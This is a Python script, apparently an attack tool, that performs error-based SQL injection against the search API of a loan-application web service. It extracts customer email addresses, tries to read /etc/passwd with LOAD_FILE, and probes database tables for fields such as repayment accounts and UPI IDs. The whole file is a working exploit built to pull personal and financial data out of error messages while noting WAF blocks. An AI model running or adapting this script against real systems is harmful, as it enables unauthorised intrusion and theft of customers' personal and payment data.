import subprocess, json, urllib.parse, re

IP = "203.0.113.10"
H = "s15.loan.flexicred.world"
DB = "shop_s15"          # <-- schema swapped to shop_s15

def sh(a):
    return subprocess.run(a, capture_output=True, text=True)

def leak(expr):
    sql = f"x' ORDER BY (SELECT EXTRACTVALUE(1,CONCAT(0x7e,{expr})))#"
    url = f"https://{H}/api/requests/search?q=" + urllib.parse.quote(sql, safe='')
    p = sh(["curl", "-sk", "-m", "15", "--path-as-is", "--resolve", f"{H}:443:{IP}",
            "-b", "jar.txt", "-o", "-", "-w", "\n%{http_code}", url])
    out = p.stdout
    lines = out.rsplit("\n", 1)
    code = lines[-1].strip() if len(lines) == 2 else "?"
    b = lines[0] if len(lines) == 2 else out
    if code == "403":
        return "WAF"
    try:
        j = json.loads(b)
    except Exception:
        return "ERR"
    msg = j.get("message", "")
    tr = j.get("trace", "")
    m = re.search(r"XPATH syntax error: '([^']*)'", msg) or \
        re.search(r"XPATH syntax error: '([^']*)'", tr)
    if m:
        return "LEAK:" + m.group(1)
    m2 = re.search(
        r"(Unknown column[^;\n]*|SELECT command denied[^;\n]*|doesn't exist[^;\n]*"
        r"|denied[^;\n]*|FUNCTION[^;\n]*)",
        msg + "\n" + tr,
    )
    return (m2.group(1) if m2 else msg)[:80]

print("=== primitives ===")
for e, l in [
    (f"(SELECT SUBSTRING(email,1,10) FROM {DB}.customers LIMIT 1)", "SUBSTRING(email,1,10)"),
    (f"(SELECT SUBSTRING((SELECT email FROM {DB}.customers LIMIT 1),1,10))", "nested SUBSTRING"),
    (f"(SELECT email FROM {DB}.customers LIMIT 1,1)", "LIMIT 1,1"),
    (f"(SELECT email FROM {DB}.customers LIMIT 2,1)", "LIMIT 2,1"),
    (f"(SELECT SUBSTRING(email,5,10) FROM {DB}.customers LIMIT 1)", "SUBSTRING offset 5"),
    ("(SELECT LOAD_FILE(0x2f6574632f706173737764))", "LOAD_FILE /etc/passwd"),
    (f"(SELECT COUNT(*) FROM {DB}.notifications)", "count notifications"),
]:
    print(f"  {l:34} -> {leak(e)}")

print("\n=== notifications columns ===")
ncols = ["id", "user_id", "customer_id", "title", "message", "body", "text", "type",
         "read", "is_read", "status", "created_at", "updated_at", "channel", "payload"]
for c in ncols:
    r = leak(f"(SELECT COUNT({c}) FROM {DB}.notifications)")
    if r.startswith("LEAK"):
        print(f"  EXISTS {c:14} -> {r}")

print("\n=== loan_requests columns ===")
lcols = ["id", "reference", "applicant_name", "loan_type", "amount_paise", "status",
         "owner_id", "customer_id", "customer_name", "purpose", "annual_rate", "rate",
         "tenure_months", "repayment_frequency", "repayment_method", "repayment_account",
         "upi_id", "documents", "history", "created_at", "submitted_at", "updated_at",
         "approved_amount", "channel", "product_code"]
for c in lcols:
    r = leak(f"(SELECT COUNT({c}) FROM {DB}.loan_requests)")
    if r.startswith("LEAK"):
        print(f"  EXISTS {c:20} -> {r}")
